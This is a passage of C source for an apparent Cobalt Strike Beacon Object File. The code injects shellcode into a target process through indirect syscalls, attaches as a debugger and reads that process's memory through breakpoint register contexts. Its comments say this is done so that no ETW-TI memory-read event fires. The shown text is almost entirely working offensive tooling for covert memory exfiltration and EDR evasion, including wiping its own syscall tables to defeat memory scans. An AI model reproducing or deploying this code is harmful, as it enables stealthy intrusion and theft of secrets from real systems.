    bof_zero((volatile BYTE *)local_map, SECTION_SIZE);
    bof_cpy((volatile BYTE *)local_map, g_reader_sc, READER_SC_SIZE);
    *(DWORD64 *)((BYTE *)local_map + SC_SRC_OFFSET) = src_addr;

    /* ---- Map remote view (RX) ---- */
    remote_map = NULL;
    view_size = 0;
    st = ISYSCALL10(&sc_map_view,
        hSection,
        hProc,
        &remote_map,
        (ULONG_PTR)0, (ULONG_PTR)0,
        (ULONG_PTR)0,
        &view_size,
        (ULONG_PTR)2,                      /* ViewUnmap */
        (ULONG_PTR)0,
        (ULONG_PTR)DE_PAGE_EXECUTE_READ);
    if (!NT_SUCCESS(st) || !remote_map) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e8", "map_r 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Allocate output buffer and CONTEXT buffer ---- */
    out_buf = (BYTE *)g_api.pRtlAllocateHeap(
        g_api.pGetProcessHeap(), 0, (SIZE_T)byte_count);
    if (!out_buf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e9", "alloc out"));
        goto cleanup;
    }
    bof_zero((volatile BYTE *)out_buf, (SIZE_T)byte_count);

    ctx_buf = (DE_CONTEXT *)g_api.pRtlAllocateHeap(
        g_api.pGetProcessHeap(), 0, sizeof(DE_CONTEXT));
    if (!ctx_buf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e10", "alloc ctx"));
        goto cleanup;
    }

    /* ---- Create remote thread at shellcode address ---- */
    st = ISYSCALL11(&sc_create_thread,
        &hThread,
        (ULONG_PTR)DE_THREAD_ALL_ACCESS,
        (ULONG_PTR)0,                      /* ObjectAttributes */
        hProc,
        remote_map,                         /* StartRoutine = shellcode */
        (ULONG_PTR)0,                      /* Argument */
        (ULONG_PTR)0,                      /* CreateFlags (not suspended) */
        (ULONG_PTR)0,                      /* ZeroBits */
        (ULONG_PTR)0x1000,                 /* StackSize */
        (ULONG_PTR)0x10000,                /* MaxStackSize */
        (ULONG_PTR)0);                     /* AttributeList */
    if (!NT_SUCCESS(st) || !hThread) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e11", "thread 0x%08x"), (unsigned)st);
        goto cleanup;
    }

    /* ---- Data collection loop ----
     * Wait for debug events from the reader thread.  Each INT3 delivers
     * a CONTEXT with 368 bytes of target data encoded in the register
     * fields.  No READVM_REMOTE ETW-TI event fires. */
    chunks_needed = (byte_count + CHUNK_SIZE - 1) / CHUNK_SIZE;
    timeout.QuadPart = -100000000LL; /* 10 second timeout per event */

    for (chunk_idx = 0; chunk_idx < chunks_needed; chunk_idx++) {
        int got_data = 0;

        for (;;) {
            bof_zero((volatile BYTE *)&wsc, sizeof(wsc));
            st = ISYSCALL3(&sc_dbg_wait, hDbg, &wsc, &timeout);

            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR,
                    EFMT("e12", "wait 0x%08x @%u"),
                    (unsigned)st, (unsigned)chunk_idx);
                goto cleanup_thread;
            }

            /* Handle debug events from our reader thread or others. */
            if (wsc.NewState == DE_DbgExceptionStateChange ||
                wsc.NewState == DE_DbgBreakpointStateChange) {

                NTSTATUS exc_code =
                    wsc.StateInfo.Exception.ExceptionRecord.ExceptionCode;

                if (exc_code == DE_STATUS_BREAKPOINT) {
                    /* This is our data delivery INT3.
                     * The CONTEXT is not directly in DBGUI_WAIT_STATE_CHANGE
                     * on modern Windows.  We need to use NtGetContextThread
                     * on the excepting thread to retrieve the full CONTEXT
                     * including XMM registers.  However, this call goes
                     * through the debug port path and does NOT fire
                     * READVM_REMOTE, only the debug CONTEXT delivery path.
                     *
                     * Actually, the debug event DOES contain the CONTEXT
                     * through the debug port message.  But the user-mode
                     * API surfaces it via NtGetContextThread on the
                     * suspended debug thread.  Since the thread is
                     * suspended by the debug event, GetThreadContext
                     * reads from KTRAP_FRAME, not MmCopyVirtualMemory.
                     *
                     * We need the thread handle from the CREATE_THREAD
                     * debug event.  For simplicity, we use our hThread
                     * handle which has THREAD_ALL_ACCESS. */

                    /* For the first exception from our shellcode thread,
                     * skip if it's the thread creation breakpoint. */
                    if (!sc_thread_seen) {
                        sc_thread_seen = 1;
                        st = ISYSCALL3(&sc_dbg_continue,
                            hDbg, &wsc.AppClientId,
                            (ULONG_PTR)DE_DBG_CONTINUE);
                        continue;
                    }

                    /* Extract register data from the CONTEXT.
                     * We use BeaconGetThreadContext which calls
                     * NtGetContextThread under the hood.  But we're
                     * in a BOF and want to avoid DFR.  Instead, we
                     * directly read the exception record and use the
                     * debug port path.
                     *
                     * On Windows, when a debugged thread hits INT3,
                     * the kernel suspends it and delivers the event.
                     * The CONTEXT (including all registers) is
                     * accessible via NtGetContextThread on the
                     * suspended thread.  This path reads from the
                     * KTRAP_FRAME, not from process VM. */

                    /* Use NtGetContextThread via indirect syscall.
                     * The thread is suspended by the debug event, so
                     * the kernel reads from KTRAP_FRAME, not from
                     * process virtual memory. */
                    {
                        DE_CONTEXT dc;
                        NTSTATUS gst;
                        bof_zero((volatile BYTE *)&dc, sizeof(dc));
                        /* CONTEXT_AMD64 | CONTEXT_INTEGER |
                         * CONTEXT_FLOATING_POINT = 0x10000A */
                        dc.ContextFlags = 0x10000Au;

                        gst = ISYSCALL2(&sc_get_ctx, hThread, &dc);
                        if (NT_SUCCESS(gst)) {
                            DWORD copy_sz = CHUNK_SIZE;
                            if (collected + copy_sz > byte_count)
                                copy_sz = byte_count - collected;

                            extract_chunk(&dc, (BYTE *)ctx_buf);
                            bof_cpy((volatile BYTE *)(out_buf + collected),
                                    (const BYTE *)ctx_buf,
                                    (SIZE_T)copy_sz);
                            collected += copy_sz;
                            got_data = 1;
                        }
                    }
                }
            } else if (wsc.NewState == DE_DbgCreateThreadStateChange) {
                /* Thread creation event from our remote thread.
                 * Just continue. */
            } else if (wsc.NewState == DE_DbgLoadDllStateChange) {
                if (wsc.StateInfo.LoadDll.FileHandle)
                    ISYSCALL1(&sc_close, wsc.StateInfo.LoadDll.FileHandle);
            } else if (wsc.NewState == DE_DbgExitThreadStateChange ||
                       wsc.NewState == DE_DbgExitProcessStateChange) {
                /* Target thread or process exited unexpectedly. */
                BeaconPrintf(CALLBACK_ERROR,
                    EFMT("e13", "exit state=%u"), (unsigned)wsc.NewState);
                goto cleanup_thread;
            }

            /* Continue the debug event */
            st = ISYSCALL3(&sc_dbg_continue,
                hDbg, &wsc.AppClientId, (ULONG_PTR)DE_DBG_CONTINUE);
            if (!NT_SUCCESS(st)) {
                BeaconPrintf(CALLBACK_ERROR,
                    EFMT("e14", "cont 0x%08x"), (unsigned)st);
                goto cleanup_thread;
            }

            if (got_data) break; /* proceed to next chunk */
        }
    }

    /* ---- Output collected data ---- */
    BeaconOutput(CALLBACK_OUTPUT, (const char *)out_buf, (int)collected);
    BeaconPrintf(CALLBACK_OUTPUT, "ok %u bytes, %u chunks",
                 (unsigned)collected, (unsigned)chunks_needed);

    /* ---- Terminate reader thread ---- */
cleanup_thread:
    if (hThread) {
        ISYSCALL2(&sc_term_thread, hThread, (ULONG_PTR)0);

        /* Drain the EXIT_THREAD debug event so the thread fully exits. */
        for (int drain = 0; drain < 10; drain++) {
            LARGE_INTEGER short_to;
            short_to.QuadPart = -10000000LL; /* 1 second */
            bof_zero((volatile BYTE *)&wsc, sizeof(wsc));
            st = ISYSCALL3(&sc_dbg_wait, hDbg, &wsc, &short_to);
            if (!NT_SUCCESS(st)) break;

            if (wsc.NewState == DE_DbgLoadDllStateChange) {
                if (wsc.StateInfo.LoadDll.FileHandle)
                    ISYSCALL1(&sc_close, wsc.StateInfo.LoadDll.FileHandle);
            }

            ISYSCALL3(&sc_dbg_continue,
                hDbg, &wsc.AppClientId, (ULONG_PTR)DE_DBG_CONTINUE);

            if (wsc.NewState == DE_DbgExitThreadStateChange)
                break;
        }
    }

cleanup:
    /* ---- Set KillOnExit = FALSE before detaching ----
     * Prevents the target process from being killed when we close
     * the debug object handle. */
    if (hDbg) {
        ULONG kill_on_exit = 0;
        ULONG ret_len = 0;
        ISYSCALL5(&sc_dbg_setinfo,
            hDbg,
            (ULONG_PTR)DE_DebugObjectKillProcessOnExitInformation,
            &kill_on_exit,
            (ULONG_PTR)sizeof(ULONG),
            &ret_len);
    }

    /* ---- Detach debugger ---- */
    if (hDbg && hProc)
        ISYSCALL2(&sc_dbg_remove, hProc, hDbg);

    /* ---- Unmap views ---- */
    if (remote_map && hProc)
        ISYSCALL2(&sc_unmap_view, hProc, remote_map);
    if (local_map)
        ISYSCALL2(&sc_unmap_view, (ULONG_PTR)((HANDLE)(LONG_PTR)-1), local_map);

    /* ---- Free buffers ---- */
    if (ctx_buf)
        g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, ctx_buf);
    if (out_buf)
        g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, out_buf);

    /* ---- Close handles ---- */
    if (hThread)  ISYSCALL1(&sc_close, hThread);
    if (hSection) ISYSCALL1(&sc_close, hSection);
    if (hDbg)     ISYSCALL1(&sc_close, hDbg);
    if (hProc)    ISYSCALL1(&sc_close, hProc);

    return (collected > 0) ? 1 : 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * Minimum: 4 (PID) + 8 (addr) + 4 (count) = 16 bytes. */
    if (!args || len < 16) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap   parser;
    DWORD   target_pid;
    DWORD   addr_lo, addr_hi;
    DWORD64 src_addr;
    DWORD   byte_count;

    PVOID   ntdll = NULL;
    PVOID   kb    = NULL;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    target_pid = (DWORD)BeaconDataInt(&parser);

    /* Source address: passed as two 32-bit ints (lo, hi).
     * Using two BeaconDataInt calls instead of BeaconDataPtr
     * for maximum loader compatibility (cli4bofs lacks DataPtr). */
    addr_lo = (DWORD)BeaconDataInt(&parser);
    addr_hi = (DWORD)BeaconDataInt(&parser);
    src_addr = (DWORD64)addr_lo | ((DWORD64)addr_hi << 32);

    byte_count = (DWORD)BeaconDataInt(&parser);

    if (target_pid == 0 || byte_count == 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad args");
        g_init = 0; return;
    }

    if (byte_count > MAX_READ_SIZE) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, kb)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT,
        "pid=%u addr=0x%llx len=%u chunk=%u",
        (unsigned)target_pid, (unsigned long long)src_addr,
        (unsigned)byte_count, (unsigned)CHUNK_SIZE);
#endif

    /* ---- Execute data exfiltration ---- */
    do_read(target_pid, src_addr, byte_count);

    /* Zero API table and syscall entries to prevent memory scanning. */
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
    bof_zero((volatile BYTE *)&sc_dbg_create, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_dbg_attach, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_dbg_wait, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_dbg_continue, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_dbg_setinfo, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_dbg_remove, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_open_proc, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_sec, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_map_view, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_unmap_view, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_thread, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_term_thread, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_get_ctx, sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_close, sizeof(SC_ENTRY));

    g_init = 0;
    }
#endif /* _WIN64 */
}
